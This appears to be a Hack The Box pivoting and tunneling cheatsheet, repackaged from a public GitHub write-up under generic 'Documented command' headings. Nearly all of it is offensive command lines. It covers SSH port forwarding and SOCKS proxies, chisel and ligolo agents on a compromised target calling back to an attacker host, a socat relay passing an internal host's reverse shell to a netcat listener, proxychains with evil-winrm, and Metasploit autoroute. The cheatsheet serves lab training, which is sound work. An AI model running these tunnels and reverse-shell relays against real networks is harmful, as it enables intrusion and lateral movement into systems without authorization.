# Pivoting & Tunneling Cheatsheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D3B2E3A06A05BE5D`
> Repository: momenbasel/htb-writeups
> Original path: resources/cheatsheets/pivoting.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/pivoting.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Hack The Box
**Difficulty:** 

## Description

Public hack the box write-up for Pivoting & Tunneling Cheatsheet.

## Concept

Public hack the box write-up for Pivoting & Tunneling Cheatsheet.

## Objective

Reproduce the documented solution for Pivoting & Tunneling Cheatsheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, netcat, socat, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Local port forward (access remote service locally)
ssh -L 8080:127.0.0.1:80 user@10.10.10.X
# Now access: http://127.0.0.1:8080

# Remote port forward (expose local service to target)
ssh -R 4444:127.0.0.1:4444 user@10.10.10.X
# Target can now reach your listener at 127.0.0.1:4444

# Dynamic port forward (SOCKS proxy)
ssh -D 1080 user@10.10.10.X
# Configure proxychains: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn internal_host

# Double pivot
ssh -L 2222:internal1:22 user@10.10.10.X
ssh -L 8080:internal2:80 -p 2222 user2@127.0.0.1

# SSH over jump host
ssh -J user@10.10.10.X user2@internal_host
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
# Attacker (server)
chisel server -p 8080 --reverse

# Target (client) - SOCKS proxy
./chisel client 10.10.14.X:8080 R:socks
# Creates SOCKS5 on attacker port 1080
# Configure proxychains: socks5 127.0.0.1 1080

# Target (client) - Port forward
./chisel client 10.10.14.X:8080 R:8888:127.0.0.1:80
# Forwards target's 127.0.0.1:80 to attacker's 8888

# Target (client) - Multiple forwards
./chisel client 10.10.14.X:8080 R:8888:internal:80 R:9999:internal:443
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
# Attacker - Start proxy
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Target - Start agent
./agent -connect 10.10.14.X:11601 -ignore-cert

# In ligolo proxy console:
session           # Select the session
ifconfig          # View target's interfaces

# Add route to internal network
sudo ip route add {target_ip}/24 dev ligolo

# Start tunnel
start

# Now access internal network directly
nmap -sT -Pn {target_ip}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
# Port forward
socat TCP-LISTEN:8080,fork TCP:internal_host:80

# Port forward with bind
socat TCP-LISTEN:8080,bind=0.0.0.0,fork TCP:127.0.0.1:80

# Reverse connection relay
# Attacker: nc -lvnp 4444
# Pivot host:
socat TCP-LISTEN:9999,fork TCP:10.10.14.X:4444
# Internal host reverse shell to pivot:9999 -> forwarded to attacker:4444
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
# Config: /etc/proxychains4.conf
# Add at bottom:
socks5 127.0.0.1 1080

# Usage
proxychains nmap -sT -Pn {target_ip}
proxychains curl http://{target_ip}
proxychains ssh user@{target_ip}
proxychains evil-winrm -i {target_ip} -u admin -p pass

# Scan through proxy (fast)
proxychains -q nmap -sT -Pn -T4 --top-ports 100 {target_ip}
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
# Add route through meterpreter session
meterpreter> run autoroute -s {target_ip}/24

# SOCKS proxy
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
run -j

# Port forward
meterpreter> portfwd add -l 8080 -p 80 -r {target_ip}
```

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `resources/cheatsheets/pivoting.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/pivoting.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
